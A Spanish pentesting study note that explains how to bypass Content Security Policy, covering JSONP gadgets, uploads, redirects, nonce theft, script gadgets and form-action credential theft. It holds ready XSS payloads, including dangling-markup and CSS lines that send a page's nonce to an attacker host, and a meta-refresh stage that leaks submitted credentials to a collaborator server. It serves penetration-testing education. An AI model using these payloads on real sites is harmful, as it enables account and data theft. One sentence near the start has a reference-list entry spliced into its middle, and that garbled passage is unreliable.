---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - XSS
  - CSP
Descripción: "Las familias de bypass de CSP que cubren los casos reales: gadgets JSONP, uploads en self, script gadgets, robo de nonce y el truco de la redirección"
Fecha de actualización: 2026-12-21
Nota previa: "[[04 - Content Security Policy (CSP)]]"
Nota siguiente: "[[06 - Evasión de filtros XSS y ofuscación]]"
Area: "[[XSS Avanzado.base|XSS Avanzado]]"
---
Que una aplicación tenga [[04 - Content Security Policy (CSP)|CSP]] no significa que esté protegida. <mark style="background: #FFB86CA6;">Una CSP débil se sortea, y evaluar la política buscando el eslabón flojo es parte del trabajo ante cualquier XSS bloqueado</mark>. El bypass depende de la política concreta y de la funcionalidad de la aplicación; estas son las familias que cubren la mayoría de casos reales.

# JSONP: el bypass clásico de allowlists

Una política que parece razonable:

```http
Content-Security-Policy: default-src 'none'; img-src 'self'; script-src 'self' https://*.google.com
```

El problema: <mark style="background: #FFB8EBA6;">muchos dominios "de confianza" alojan endpoints `JSONP`</mark>. JSONP devuelve datos envueltos en una llamada a la función que tú indicas en el parámetro `callback`, servidos vía `<script>` (exento de la [[02 - Same-Origin Policy y CORS|SOP]]). Si controlas el callback, controlas el JavaScript que ejecuta el endpoint:

```html
<script src="https://accounts.google.com/o/oauth2/revoke?callback=alert(1);"></script>
```

El script viene de un host permitido, así que la CSP lo autoriza. Ese endpoint concreto es ilustrativo —muchos gadgets de Google se han retirado—. <mark style="background: #FF5582A6;">El repositorio [CSPBypass](https://github.com/renniepak/CSPBypass)
> - [PortSwigger Research — Blind trust: stealing credentials through CSP](https://portswigger.net/research/blind-trust-stealing-credentials-through-csp) (Gareth Heyes, 11-nov-2026) — la técnica de `form-action`, los dos `meta` verbatim y el hecho de que `form-action` no hereda de `default-src`. Consultado el 2026-12-21 mantiene la lista viva por dominio</mark>: primera parada cuando una política permite un host conocido.

> [!warning]+ La allowlist envejece, y el fabricante suele ser su propio gadget
> Dos patrones que las revisiones de CSP casi nunca cubren, ambos confirmados en incidentes de 2025:
> - **Dominios caducados que siguen en la allowlist.** En `ForcedLeak` (Salesforce Agentforce, CVSS 9.4) el canal de exfiltración fue un dominio permitido por la CSP que había expirado; los investigadores lo recompraron por unos 5 $. Es un [[00 - Fundamentos de Subdomain Takeover|takeover]] que además atraviesa un control de seguridad.
> - **Proxies y endpoints del propio fabricante.** El proxy de imágenes `Camo` de GitHub y una API de preview de Microsoft Teams sirvieron para exfiltrar a través de dominios que la política permitía por diseño.
>
> Al auditar, la allowlist se trata como superficie: cada host se comprueba por gadgets JSONP, redirecciones abiertas, proxies de recursos **y registro del dominio**. Detalle en [[06 - EchoLeak y la exfiltración zero-click]].

# `'self'` no es seguro por sí solo

`script-src 'self'` parece sólido. Pero <mark style="background: #8000E1A6;">si la aplicación permite subir ficheros, puedes alojar tu JavaScript en el propio origen</mark>:

```html
<script src="/uploads/avatar.jpg"></script>
```

Y el detalle que mucha gente no sabe: **no hace falta que la extensión sea `.js`**. Un `<script src>` ejecuta el contenido como JavaScript independientemente del `Content-Type`, salvo que el servidor envíe `X-Content-Type-Options: nosniff` — con `nosniff`, el navegador exige un tipo MIME de JavaScript y rechaza el fichero. <mark style="background: #FFB86CA6;">Comprobar si el endpoint de descarga manda `nosniff` decide si este bypass está disponible</mark>.

Variantes del mismo principio: cualquier endpoint del origen que refleje contenido controlado (un endpoint de búsqueda que devuelva JSON con tu entrada dentro, un generador de CSV), o un *open redirect* en el origen que apunte a tu servidor.

# El truco de la redirección: las rutas no se aplican

Este es el bypass que más sorprende y está en la especificación. Si la política restringe por **ruta**:

```http
Content-Security-Policy: script-src https://cdn.htb/libs/
```

…y encuentras en `cdn.htb` un redirector abierto, puedes saltar la restricción de ruta: <mark style="background: #FF5582A6;">cuando la carga de un recurso pasa por una redirección, el algoritmo de matching de CSP **ignora la parte de ruta** de la expresión de origen</mark> (para no filtrar información sobre a dónde redirige el servidor).

```html
<script src="https://cdn.htb/libs/redirect?url=https://cdn.htb/uploads/evil.js"></script>
```

El navegador comprueba la ruta contra la URL inicial —que casa— y tras el redirect ya solo valida el origen. Fuente: [W3C CSP3 — matching paths y redirects](https://www.w3.org/TR/CSP3/#match-paths).

# Robar el nonce

Contra una política de nonces, el nonce es impredecible... pero está escrito en el HTML. <mark style="background: #ADCCFFA6;">Si tienes inyección de HTML sin ejecución de JS, puedes **leer** el nonce y reutilizarlo</mark>.

```html
<!-- Dangling markup: captura el HTML que sigue, nonce incluido, y lo manda fuera -->
<img src="https://x.yz/leak?d=
```

```html
<!-- Vía CSS, carácter a carácter: funciona si style-src permite tu origen -->
<style>script[nonce^="a"] { background: url(https://x.yz/?a) }</style>
```

Con el nonce en la mano, el payload definitivo lo lleva:

```html
<script nonce="EL_NONCE_ROBADO">alert(document.domain)</script>
```

> [!warning]+ Los navegadores han puesto defensas aquí
> Chrome **oculta el atributo `nonce`** del DOM serializado y de `getAttribute()` precisamente para frustrar este robo (hay que leerlo del HTML crudo recibido, no del DOM), y bloquea ciertos caracteres sin codificar en las URLs para limitar el *dangling markup*. <mark style="background: #FFB8EBA6;">Sigue funcionando en los casos en que puedes recuperar el HTML original</mark> —una segunda petición desde tu propio payload, el `innerHTML` de un contenedor, un reflejo en otra página—, así que vale la pena intentarlo antes de darlo por cerrado.

# Script gadgets: el bypass que `strict-dynamic` no cierra

`'strict-dynamic'` elimina la familia de las allowlists, pero introduce otra: <mark style="background: #FFB86CA6;">si un script ya confiado carga otros scripts a partir de datos del DOM, controlar el DOM equivale a controlar qué se carga</mark>. Eso es un *script gadget*.

Los patrones habituales viven en el propio código de la aplicación:

```javascript
// Cargador dirigido por atributos del DOM: clásico en bundlers y en analítica
document.querySelectorAll('[data-module]').forEach(el => {
  const s = document.createElement('script');
  s.src = '/modules/' + el.dataset.module + '.js';   // ← el gadget
  document.head.appendChild(s);
});
```

Con inyección de HTML basta `<div data-module="../../uploads/evil">` para que un script **confiado** cargue el tuyo, y `strict-dynamic` lo autoriza porque viene de un script autorizado. La misma idea con `'unsafe-eval'` y frameworks que evalúan expresiones:

```html
<!-- AngularJS con unsafe-eval: la plantilla es el gadget -->
<div ng-app>{{constructor.constructor('alert(document.domain)')()}}</div>
```

<mark style="background: #8000E1A6;">Es la línea de investigación de Lekies y Kotowicz: el código legítimo de la página es la herramienta de bypass</mark>, y por eso ninguna CSP protege a una aplicación que contiene gadgets. La metodología para encontrarlos: buscar en el bundle `createElement('script')`, `appendChild`, `eval`, `new Function`, `setAttribute('src'`, `import(` y ver qué datos del DOM alimentan esas llamadas.

# `form-action`: robar credenciales sin ejecutar nada

Hay un bypass que no necesita JavaScript en absoluto, y que una CSP aparentemente perfecta no para. <mark style="background: #FF5582A6;">`form-action` **no hace fallback a `default-src`**</mark>. Si la política no la declara, el envío de formularios no está restringido a ninguna parte — y `default-src 'none'` no la cubre.

Pero el caso interesante es el contrario, cuando **sí** está declarada:

```http
Content-Security-Policy: default-src 'none'; form-action 'self'; style-src 'nonce-...'
```

Esto parece cerrado: nada de scripts, nada de conexiones, y los formularios solo al propio origen. La precondición del ataque es un sink de HTML injection reflejado, y el flujo tiene dos etapas:

1. **Inyectas un formulario sin atributo `action`.** Un formulario sin `action` envía **a la propia página**, y eso `'self'` lo permite. El formulario pide usuario y contraseña, y lleva un `<textarea>` con el nombre del parámetro vulnerable, cargado con el payload de la etapa 2.
2. **La víctima envía el formulario** y la respuesta refleja el payload de la etapa 2 como HTML real:

```html
<meta name=referrer content=unsafe-url>
<meta http-equiv=refresh content="5%3burl=https://COLLABORATOR">
```

El `referrer` con `unsafe-url` hace que el navegador mande la **URL completa** en el `Referer`, y el meta refresh navega al servidor del atacante. <mark style="background: #8000E1A6;">Como las credenciales viajaron en la query string del envío, aparecen en el `Referer` que recibe el atacante</mark>.

La clave de por qué funciona: **CSP no restringe ni el envío del formulario a `'self'` ni el meta refresh**. No hay script que bloquear, así que `script-src 'none'` es irrelevante.

> [!important]+ Qué cambia en la revisión de una CSP
> Dos comprobaciones que suelen faltar:
> - **¿Está `form-action` declarada?** Si no, está abierta aunque haya `default-src 'none'`. No se hereda.
> - **¿Hay algún sink de HTML injection**, aunque sea en un contexto donde el XSS esté descartado por la CSP? Con `form-action 'self'` sigue siendo robo de credenciales.
>
> La técnica la publicó Gareth Heyes en PortSwigger Research, que acredita el hallazgo independiente a Rafał Wójcicki (AFINE).

# Exfiltrar sin ejecutar

Cuando `script-src` es inexpugnable pero otras directivas no, el objetivo cambia: ya no ejecutas, **filtras**.

| Si falta o es permisivo… | Vector |
| - | - |
| `base-uri` | `<base href="https://x.yz/">` secuestra todas las rutas relativas de scripts |
| `form-action` | Reescribir el `action` de un formulario existente: las credenciales que el usuario envíe van a tu servidor |
| `object-src` | `<object data="data:text/html,<script>...">` |
| `img-src` | Dangling markup, o `<img src>` construido con datos del DOM |
| `connect-src` abierto | `fetch` directo |
| Nada de lo anterior | Navegación (`location=`) y DNS prefetch: ninguna directiva de fetch los cubre |

# Herramientas y método

1. <mark style="background: #FF5582A6;">**[CSP Evaluator](https://csp-evaluator.withgoogle.com/)**</mark> primero: pega la política y te marca `'unsafe-inline'`, hosts con JSONP conocido y directivas ausentes. Treinta segundos.
2. **[CSPBypass](https://github.com/renniepak/CSPBypass)**: busca por host permitido si hay gadget conocido.
3. **Comprobar el registro** de cada dominio de la allowlist (`whois`): un dominio caducado es un bypass y un hallazgo propio.
4. **Recoger la CSP de cada endpoint**, no solo de la portada, y comparar nonces entre dos respuestas.
5. **Buscar gadgets** en los bundles con los patrones de la sección anterior.

> [!warning]+ Evalúa la política en su contexto, no en abstracto
> Ninguna CSP es "segura" o "insegura" en el vacío. `script-src 'self'` es sólido en una app sin uploads y trivial en una que los permita. <mark style="background: #FFB86CA6;">El bypass sale de la combinación de la política **y** la funcionalidad</mark>: uploads, redirects, endpoints que reflejan, frameworks, hosts de terceros. Se analizan juntas o no se analiza nada.

> [!important]+ Reportar un bypass de CSP solo
> Un bypass de CSP sin una inyección que explotarlo **no es una vulnerabilidad**: es una debilidad de configuración, y la mayoría de programas lo cierran como *informational*. Al contrario, si tienes un XSS y además has saltado la CSP, dilo explícitamente en el informe: <mark style="background: #8000E1A6;">has derrotado el control compensatorio en el que el equipo confiaba, y eso sube la severidad</mark>.

El orden de lectura de la política y qué familia de bypass aplica a cada una están resumidos en [[18 - Playbook de XSS avanzado]].

La CSP es una barrera; la otra son los filtros de entrada y los WAF. La evasión avanzada de esos filtros cierra esta parte: [[06 - Evasión de filtros XSS y ofuscación]].

> [!info]+ Fuentes de referencia
> - [W3C — CSP Level 3, matching de rutas y redirects](https://www.w3.org/TR/CSP3/#match-paths)
> - [Google research — "CSP Is Dead, Long Live CSP"](https://research.google/pubs/pub45542/) (Weichselbaum, Spagnuolo, Lekies, Janc) — el porqué de `strict-dynamic`.
> - [Lekies & Kotowicz — "Code-Reuse Attacks for the Web: Breaking XSS Mitigations via Script Gadgets"](https://acmccs.github.io/papers/p1709-lekiesA.pdf) (CCS 2017)
> - [PortSwigger — Bypassing CSP](https://portswigger.net/web-security/cross-site-scripting/content-security-policy) · [CSPBypass](https://github.com/renniepak/CSPBypass)
